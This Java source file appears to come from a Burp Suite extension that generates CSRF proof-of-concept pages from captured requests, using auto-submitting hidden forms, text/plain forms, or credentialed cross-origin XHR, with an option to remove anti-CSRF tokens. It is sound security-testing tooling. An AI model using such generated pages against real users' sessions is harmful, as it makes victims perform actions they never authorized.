package com.adminsec.csrfpoc;

import burp.api.montoya.http.message.ContentType;
import burp.api.montoya.http.message.HttpHeader;
import burp.api.montoya.http.message.params.HttpParameterType;
import burp.api.montoya.http.message.params.ParsedHttpParameter;
import burp.api.montoya.http.message.requests.HttpRequest;

import java.net.URI;
import java.util.ArrayList;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Locale;
import java.util.Objects;
import java.util.Set;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public final class PocGenerator {
    private static final Pattern CSRF_NAME = Pattern.compile(
            "(?i)(?:^|[_-])(?:csrf|xsrf|anti[_-]?csrf|authenticity)(?:$|[_-])|token");
    private static final Pattern BOUNDARY = Pattern.compile("(?i)(?:^|;)\\s*boundary=(?:\\\"([^\\\"]+)\\\"|([^;\\s]+))");
    private static final Pattern PART_NAME = Pattern.compile("(?i)\\bname=(?:\\\"([^\\\"]*)\\\"|([^;\\s]+))");
    private static final Pattern FILE_NAME = Pattern.compile("(?i)\\bfilename=(?:\\\"[^\\\"]*\\\"|[^;\\s]+)");
    private static final Set<String> BLOCKED_HEADERS = Set.of(
            "accept-charset", "accept-encoding", "access-control-request-headers",
            "access-control-request-method", "authorization", "connection", "content-length",
            "cookie", "cookie2", "date", "dnt", "expect", "host", "keep-alive", "origin",
            "proxy-authorization", "referer", "te", "trailer", "transfer-encoding", "upgrade",
            "user-agent", "via");
    private static final Set<String> CORS_SAFE_HEADERS = Set.of(
            "accept", "accept-language", "content-language", "content-type", "range");
    private static final Set<String> SIMPLE_CONTENT_TYPES = Set.of(
            "application/x-www-form-urlencoded", "multipart/form-data", "text/plain");

    public PocResult generate(HttpRequest request, PocOptions requestedOptions) {
        Objects.requireNonNull(request, "request");
        PocOptions options = requestedOptions == null ? PocOptions.defaults() : requestedOptions;
        RequestData data = RequestData.from(request);
        validateUrl(data.url);
        CsrfTechnique technique = options.technique() == CsrfTechnique.AUTO ? automaticTechnique(data) : options.technique();
        return switch (technique) {
            case AUTO -> throw new IllegalStateException("Auto technique was not resolved");
            case HTML_FORM -> htmlForm(data, options);
            case PLAIN_TEXT_FORM -> plainTextForm(data, options);
            case XHR -> xhr(data, options);
        };
    }

    private static CsrfTechnique automaticTechnique(RequestData data) {
        if (data.method.equals("GET")) return CsrfTechnique.HTML_FORM;
        if (data.method.equals("POST") && (data.contentType == ContentType.URL_ENCODED
                || (!data.bodyParameters.isEmpty() && data.contentType != ContentType.JSON
                && data.contentType != ContentType.XML))) return CsrfTechnique.HTML_FORM;
        if (data.method.equals("POST") && data.contentType == ContentType.MULTIPART
                && multipartBoundary(data.contentTypeHeader) != null) return CsrfTechnique.HTML_FORM;
        if (data.method.equals("POST") && !data.body.isEmpty() && data.body.contains("=")) {
            return CsrfTechnique.PLAIN_TEXT_FORM;
        }
        return CsrfTechnique.XHR;
    }

    private static PocResult htmlForm(RequestData data, PocOptions options) {
        LinkedHashSet<String> warnings = commonWarnings();
        String method;
        String action;
        String enctype = null;
        List<NameValue> fields = new ArrayList<>();
        List<String> fileFields = new ArrayList<>();

        if (data.method.equals("GET")) {
            method = "GET";
            action = withoutQuery(data.url);
            fields.addAll(data.urlParameters);
        } else if (data.method.equals("POST") && data.contentType == ContentType.MULTIPART) {
            method = "POST";
            action = withoutFragment(data.url);
            enctype = "multipart/form-data";
            String boundary = multipartBoundary(data.contentTypeHeader);
            Multipart multipart = boundary == null ? Multipart.empty() : parseMultipart(data.body, boundary);
            fields.addAll(multipart.fields);
            fileFields.addAll(multipart.fileFields);
            warnings.add("The browser creates a new multipart boundary, so the request is semantically similar but not byte-for-byte identical.");
            if (boundary == null || (fields.isEmpty() && fileFields.isEmpty())) {
                warnings.add("The multipart body could not be parsed completely; use the XHR technique for an exact raw body.");
            }
            if (!fileFields.isEmpty()) {
                warnings.add("Browsers cannot prefill file inputs. Select the original file manually before submitting.");
            }
        } else {
            method = "POST";
            action = withoutFragment(data.url);
            fields.addAll(data.bodyParameters);
            if (!data.method.equals("POST")) {
                warnings.add("HTML forms only support GET and POST; this best-effort PoC changes " + data.method + " to POST.");
            }
            if (data.contentType != ContentType.URL_ENCODED && data.contentType != ContentType.NONE) {
                warnings.add("The selected body is not URL-encoded and cannot be reproduced exactly by a standard HTML form.");
            }
            if (fields.isEmpty() && !data.body.isEmpty()) {
                warnings.add("No form fields were identified in the request body; use Plain text form or XHR instead.");
            }
        }

        int before = fields.size() + fileFields.size();
        if (options.stripCsrfParameters()) {
            fields.removeIf(value -> isCsrfName(value.name));
            fileFields.removeIf(PocGenerator::isCsrfName);
            int removed = before - fields.size() - fileFields.size();
            warnings.add(removed > 0
                    ? "Removed " + removed + " CSRF-like parameter(s). This does not prove the endpoint is vulnerable."
                    : "No CSRF-like form parameter was identified for removal.");
        }

        boolean autoSubmit = options.autoSubmit() && fileFields.isEmpty();
        String html = formDocument(method, action, enctype, fields, fileFields, autoSubmit, warnings);
        return result(html, CsrfTechnique.HTML_FORM, warnings);
    }

    private static PocResult plainTextForm(RequestData data, PocOptions options) {
        LinkedHashSet<String> warnings = commonWarnings();
        warnings.add("This technique changes the request Content-Type to text/plain and the browser appends a line ending.");
        if (!data.method.equals("POST")) {
            warnings.add("Plain-text HTML forms require POST; this best-effort PoC changes " + data.method + " to POST.");
        }
        if (options.stripCsrfParameters()) {
            warnings.add("CSRF-like parameters were not removed because the raw body cannot be edited safely as structured form data.");
        }

        int equals = data.body.indexOf('=');
        String name;
        String value;
        if (equals < 0) {
            name = data.body;
            value = "";
            warnings.add("The original body has no equals character. The browser will introduce one, so this is only a best-effort PoC.");
        } else {
            name = data.body.substring(0, equals);
            value = data.body.substring(equals + 1);
        }
        List<NameValue> fields = List.of(new NameValue(name, value));
        String html = formDocument("POST", withoutFragment(data.url), "text/plain", fields,
                List.of(), options.autoSubmit(), warnings);
        return result(html, CsrfTechnique.PLAIN_TEXT_FORM, warnings);
    }

    private static PocResult xhr(RequestData data, PocOptions options) {
        LinkedHashSet<String> warnings = commonWarnings();
        warnings.add("Cross-origin XHR is governed by CORS. The browser may send the request but block access to its response.");
        List<HttpHeader> includedHeaders = new ArrayList<>();
        boolean omittedBrowserHeader = false;
        boolean omittedAuthorization = false;
        boolean removedCsrfHeader = false;
        for (HttpHeader header : data.headers) {
            String name = header.name() == null ? "" : header.name().trim();
            String lower = name.toLowerCase(Locale.ROOT);
            if (lower.equals("authorization") || lower.equals("proxy-authorization")) omittedAuthorization = true;
            if (isBlockedHeader(lower)) { omittedBrowserHeader = true; continue; }
            if (options.stripCsrfParameters() && isCsrfName(name)) { removedCsrfHeader = true; continue; }
            includedHeaders.add(header);
        }
        if (omittedBrowserHeader) {
            warnings.add("Browser-controlled headers, Cookie, and credential headers were omitted from the generated script.");
        }
        if (omittedAuthorization) {
            warnings.add("Authorization was omitted. Unlike cookies, browsers do not normally attach it ambiently to a cross-site request.");
        }
        if (removedCsrfHeader) {
            warnings.add("Removed CSRF-like request header(s). This does not prove the endpoint is vulnerable.");
        }
        if (options.stripCsrfParameters() && !data.body.isEmpty()) {
            warnings.add("The raw request body was left unchanged because removing token fields from arbitrary data could alter its meaning.");
        }

        List<String> preflight = preflightReasons(data.method, includedHeaders);
        if (!preflight.isEmpty()) {
            warnings.add("This request is likely to trigger a CORS preflight due to: " + String.join(", ", preflight)
                    + ". The target must explicitly allow it.");
        }

        StringBuilder script = new StringBuilder();
        script.append("function sendRequest() {\n")
                .append("    const xhr = new XMLHttpRequest();\n")
                .append("    xhr.open(").append(js(data.method)).append(", ").append(js(withoutFragment(data.url))).append(", true);\n")
                .append("    xhr.withCredentials = true;\n");
        for (HttpHeader header : includedHeaders) {
            script.append("    xhr.setRequestHeader(").append(js(header.name())).append(", ")
                    .append(js(header.value())).append(");\n");
        }
        script.append("    xhr.onload = () => console.log('CSRF PoC response status:', xhr.status);\n")
                .append("    xhr.onerror = () => console.warn('The browser blocked the response or request. Check Proxy history and CORS.');\n");
        if (data.method.equals("GET") || data.method.equals("HEAD")) script.append("    xhr.send(null);\n");
        else script.append("    xhr.send(").append(js(data.body)).append(");\n");
        script.append("}\n");
        if (options.autoSubmit()) script.append("window.addEventListener('load', sendRequest);\n");

        StringBuilder html = documentStart("Cross-origin XHR CSRF PoC", warnings);
        html.append("  <button type=\"button\" onclick=\"sendRequest()\">Send request</button>\n")
                .append("  <script>\n").append(script).append("  </script>\n")
                .append("</body>\n</html>\n");
        return result(html.toString(), CsrfTechnique.XHR, warnings);
    }

    private static String formDocument(String method, String action, String enctype, List<NameValue> fields,
                                       List<String> fileFields, boolean autoSubmit, Set<String> warnings) {
        StringBuilder html = documentStart("CSRF form PoC", warnings);
        html.append("  <form id=\"csrf-form\" action=\"").append(html(action)).append("\" method=\"")
                .append(html(method)).append("\"");
        if (enctype != null) html.append(" enctype=\"").append(html(enctype)).append("\"");
        html.append(">\n");
        for (NameValue field : fields) {
            html.append("    <input type=\"hidden\" name=\"").append(html(field.name)).append("\" value=\"")
                    .append(html(field.value)).append("\">\n");
        }
        for (String file : fileFields) {
            html.append("    <label>").append(html(file)).append(": <input type=\"file\" name=\"")
                    .append(html(file)).append("\"></label><br>\n");
        }
        html.append("    <button type=\"submit\">Submit request</button>\n  </form>\n");
        if (autoSubmit) {
            html.append("  <script>document.getElementById('csrf-form').submit();</script>\n");
        }
        html.append("</body>\n</html>\n");
        return html.toString();
    }

    private static StringBuilder documentStart(String title, Set<String> warnings) {
        StringBuilder html = new StringBuilder("<!doctype html>\n<html lang=\"en\">\n<head>\n")
                .append("  <meta charset=\"utf-8\">\n  <meta name=\"referrer\" content=\"no-referrer\">\n")
                .append("  <title>").append(html(title)).append("</title>\n")
                .append("  <style>body{font-family:sans-serif;max-width:70rem;margin:2rem auto;padding:0 1rem}")
                .append(".warning{border-left:.3rem solid #d97706;background:#fff7ed;padding:.75rem 1rem}")
                .append("code{overflow-wrap:anywhere}</style>\n</head>\n<body>\n")
                .append("  <h1>").append(html(title)).append("</h1>\n")
                .append("  <p>Generated locally for authorized manual testing. Review every field before use.</p>\n");
        if (!warnings.isEmpty()) {
            html.append("  <div class=\"warning\"><strong>Compatibility warnings</strong><ul>\n");
            for (String warning : warnings) html.append("    <li>").append(html(warning)).append("</li>\n");
            html.append("  </ul></div>\n");
        }
        return html;
    }

    private static LinkedHashSet<String> commonWarnings() {
        LinkedHashSet<String> warnings = new LinkedHashSet<>();
        warnings.add("SameSite cookie settings and other browser controls may prevent ambient credentials from being sent cross-site.");
        return warnings;
    }

    private static PocResult result(String html, CsrfTechnique technique, Set<String> warnings) {
        return new PocResult(html, technique, new ArrayList<>(warnings));
    }

    private static List<String> preflightReasons(String method, List<HttpHeader> headers) {
        LinkedHashSet<String> reasons = new LinkedHashSet<>();
        if (!Set.of("GET", "HEAD", "POST").contains(method)) reasons.add("method " + method);
        for (HttpHeader header : headers) {
            String name = header.name().toLowerCase(Locale.ROOT);
            if (!CORS_SAFE_HEADERS.contains(name)) reasons.add("header " + header.name());
            if (name.equals("content-type")) {
                String value = baseContentType(header.value());
                if (!SIMPLE_CONTENT_TYPES.contains(value)) reasons.add("Content-Type " + value);
            }
        }
        return new ArrayList<>(reasons);
    }

    private static boolean isBlockedHeader(String lowerName) {
        return BLOCKED_HEADERS.contains(lowerName) || lowerName.startsWith("sec-") || lowerName.startsWith("proxy-");
    }

    private static boolean isCsrfName(String name) {
        return name != null && CSRF_NAME.matcher(name).find();
    }

    private static String multipartBoundary(String contentType) {
        if (contentType == null) return null;
        Matcher matcher = BOUNDARY.matcher(contentType);
        return matcher.find() ? Objects.requireNonNullElse(matcher.group(1), matcher.group(2)) : null;
    }

    private static Multipart parseMultipart(String body, String boundary) {
        if (body == null || boundary == null || boundary.isEmpty()) return Multipart.empty();
        List<NameValue> fields = new ArrayList<>();
        List<String> files = new ArrayList<>();
        String[] parts = body.split(Pattern.quote("--" + boundary), -1);
        for (String raw : parts) {
            String part = stripPartEdges(raw);
            if (part.isEmpty() || part.equals("--")) continue;
            int separator = part.indexOf("\r\n\r\n");
            int separatorLength = 4;
            if (separator < 0) { separator = part.indexOf("\n\n"); separatorLength = 2; }
            if (separator < 0) continue;
            String rawHeaders = part.substring(0, separator);
            String value = stripTrailingLineBreak(part.substring(separator + separatorLength));
            String disposition = rawHeaders.lines()
                    .filter(line -> line.toLowerCase(Locale.ROOT).startsWith("content-disposition:"))
                    .findFirst().orElse("");
            Matcher name = PART_NAME.matcher(disposition);
            if (!name.find()) continue;
            String fieldName = Objects.requireNonNullElse(name.group(1), name.group(2));
            if (FILE_NAME.matcher(disposition).find()) files.add(fieldName);
            else fields.add(new NameValue(fieldName, value));
        }
        return new Multipart(fields, files);
    }

    private static String stripPartEdges(String raw) {
        String value = raw;
        while (value.startsWith("\r\n")) value = value.substring(2);
        while (value.startsWith("\n")) value = value.substring(1);
        if (value.endsWith("--\r\n")) value = value.substring(0, value.length() - 4);
        else if (value.endsWith("--\n")) value = value.substring(0, value.length() - 3);
        return value;
    }

    private static String stripTrailingLineBreak(String value) {
        if (value.endsWith("\r\n")) return value.substring(0, value.length() - 2);
        if (value.endsWith("\n")) return value.substring(0, value.length() - 1);
        return value;
    }

    private static String baseContentType(String value) {
        if (value == null) return "";
        return value.split(";", 2)[0].trim().toLowerCase(Locale.ROOT);
    }

    private static void validateUrl(String value) {
        try {
            URI uri = URI.create(value);
            String scheme = uri.getScheme();
            if (scheme == null || (!scheme.equalsIgnoreCase("http") && !scheme.equalsIgnoreCase("https"))
                    || uri.getHost() == null || uri.getRawUserInfo() != null) {
                throw new IllegalArgumentException("Only absolute HTTP/HTTPS URLs without user information are supported");
            }
        } catch (IllegalArgumentException invalid) {
            throw new IllegalArgumentException("Cannot generate a CSRF PoC for this URL: " + value, invalid);
        }
    }

    private static String withoutFragment(String value) {
        int fragment = value.indexOf('#');
        return fragment < 0 ? value : value.substring(0, fragment);
    }

    private static String withoutQuery(String value) {
        String clean = withoutFragment(value);
        int query = clean.indexOf('?');
        return query < 0 ? clean : clean.substring(0, query);
    }

    static String html(String value) {
        if (value == null) return "";
        return value.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
                .replace("\"", "&quot;").replace("'", "&#39;");
    }

    static String js(String value) {
        if (value == null) return "\"\"";
        StringBuilder out = new StringBuilder(value.length() + 16).append('"');
        for (int i = 0; i < value.length(); i++) {
            char c = value.charAt(i);
            switch (c) {
                case '\\' -> out.append("\\\\");
                case '"' -> out.append("\\\"");
                case '\b' -> out.append("\\b");
                case '\f' -> out.append("\\f");
                case '\n' -> out.append("\\n");
                case '\r' -> out.append("\\r");
                case '\t' -> out.append("\\t");
                default -> {
                    if (c < 0x20 || c == '<' || c == '>' || c == '&' || c == '\u2028' || c == '\u2029') {
                        out.append(String.format(Locale.ROOT, "\\u%04x", (int) c));
                    } else out.append(c);
                }
            }
        }
        return out.append('"').toString();
    }

    private record NameValue(String name, String value) {
        NameValue {
            name = Objects.requireNonNullElse(name, "");
            value = Objects.requireNonNullElse(value, "");
        }
    }

    private record Multipart(List<NameValue> fields, List<String> fileFields) {
        static Multipart empty() { return new Multipart(List.of(), List.of()); }
    }

    private record RequestData(String method, String url, ContentType contentType, String contentTypeHeader,
                               String body, List<NameValue> urlParameters, List<NameValue> bodyParameters,
                               List<HttpHeader> headers) {
        static RequestData from(HttpRequest request) {
            String method = Objects.requireNonNullElse(request.method(), "GET").toUpperCase(Locale.ROOT);
            String url = Objects.requireNonNullElse(request.url(), "");
            ContentType contentType = Objects.requireNonNullElse(request.contentType(), ContentType.NONE);
            String body = Objects.requireNonNullElse(request.bodyToString(), "");
            String contentTypeHeader = request.hasHeader("Content-Type")
                    ? Objects.requireNonNullElse(request.headerValue("Content-Type"), "") : "";
            return new RequestData(method, url, contentType, contentTypeHeader, body,
                    parameters(request, HttpParameterType.URL), parameters(request, HttpParameterType.BODY),
                    List.copyOf(request.headers()));
        }

        private static List<NameValue> parameters(HttpRequest request, HttpParameterType type) {
            List<NameValue> values = new ArrayList<>();
            for (ParsedHttpParameter parameter : request.parameters(type)) {
                values.add(new NameValue(parameter.name(), parameter.value()));
            }
            return values;
        }
    }
}
